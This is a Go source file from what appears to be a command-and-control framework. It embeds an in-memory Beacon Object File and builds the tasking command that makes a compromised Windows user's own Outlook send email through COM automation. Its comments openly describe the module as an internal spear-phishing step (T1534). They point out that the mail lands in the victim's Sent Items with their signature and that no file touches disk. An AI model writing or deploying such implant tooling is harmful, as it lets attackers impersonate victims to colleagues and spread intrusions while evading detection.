// Package outlookbof ships the prebuilt outlook-send BOF and the helper to
// dispatch it to a peer. The object is compiled from bof-src/outlook/ (see that
// directory's build.sh) and embedded here so the controller can hand a Windows
// rascal an Outlook-COM mailer that runs entirely in memory — no object touches
// the target disk.
//
// The BOF drives the logged-on user's own Outlook profile through the OLE
// Automation (IDispatch late-binding) object model — CreateItem(olMailItem),
// set To/Subject/HTMLBody, optionally Attachments.Add, then Send() — so the
// mail is sent BY outlook.exe on behalf of the user. Unlike the pkg/mail SMTP
// `spearphish` path it therefore (a) lands in the user's Sent Items, (b) carries
// the user's signature, and (c) needs no SMTP relay (works where :25/:587 is
// blocked). This is Primitiv 2 of the internal spear-phishing blueprint (T1534).
//
// HONEST SCOPE (mirrored in the command help + bof-src/outlook/README.md):
// requires an interactive session with a logged-on Outlook/MAPI profile; the
// modern Outlook programmatic-access guard ("a program is trying to send mail
// on your behalf") is NOT defeated here — a documented rest-gap. The loud IOC is
// a non-Outlook process instantiating the Outlook.Application COM server
// (detection/sigma/outlook_com_automation.yml).
//
// Windows-x64 only: the COM object model + OLE Automation ABI has no portable
// equivalent. Object() returns an error on any other target.
package outlookbof

import (
	"embed"
	"encoding/base64"
	"fmt"

	"internal/sync-mesh/pkg/bof"
)

//go:embed objs/outlook-send.coff.x64.o
var objFS embed.FS

// Object returns the embedded BOF object for the given target OS/arch. The
// outlook-send BOF is Windows-x64 only; every other target is an explicit,
// honest error rather than a silent no-op.
func Object(os, arch string) ([]byte, error) {
	switch os {
	case "windows", "win":
		switch arch {
		case "", "x64", "amd64", "x86_64":
			data, err := objFS.ReadFile("objs/outlook-send.coff.x64.o")
			if err != nil {
				return nil, fmt.Errorf("outlookbof: embedded object missing: %w", err)
			}
			return data, nil
		default:
			return nil, fmt.Errorf("outlookbof: unsupported arch %q (Windows x64 only)", arch)
		}
	default:
		return nil, fmt.Errorf("outlookbof: unsupported OS %q — outlook-send is a Windows x64 COM BOF (Outlook object model); no equivalent on this target", os)
	}
}

// BuildPayload returns the full `bof <base64_obj> go <base64_args>` command
// string to send to a Windows rascal.
//
// to is one or more recipients, ';'-separated (SMTP addresses or Outlook
// display names — Outlook resolves against the profile's address book). subject
// and body are the mail subject and HTML body (body is set as HTMLBody so the
// user's configured signature is preserved). attach is an optional local path
// ON THE TARGET to attach ("" = none). Args are packed in the Beacon format in
// the order the BOF's go() reads them: to, subject, body, attach.
func BuildPayload(os, arch, to, subject, body, attach string) (string, error) {
	obj, err := Object(os, arch)
	if err != nil {
		return "", err
	}
	args := bof.PackArgs(to, subject, body, attach)
	return "bof " + base64.StdEncoding.EncodeToString(obj) + " go " +
		base64.StdEncoding.EncodeToString(args), nil
}
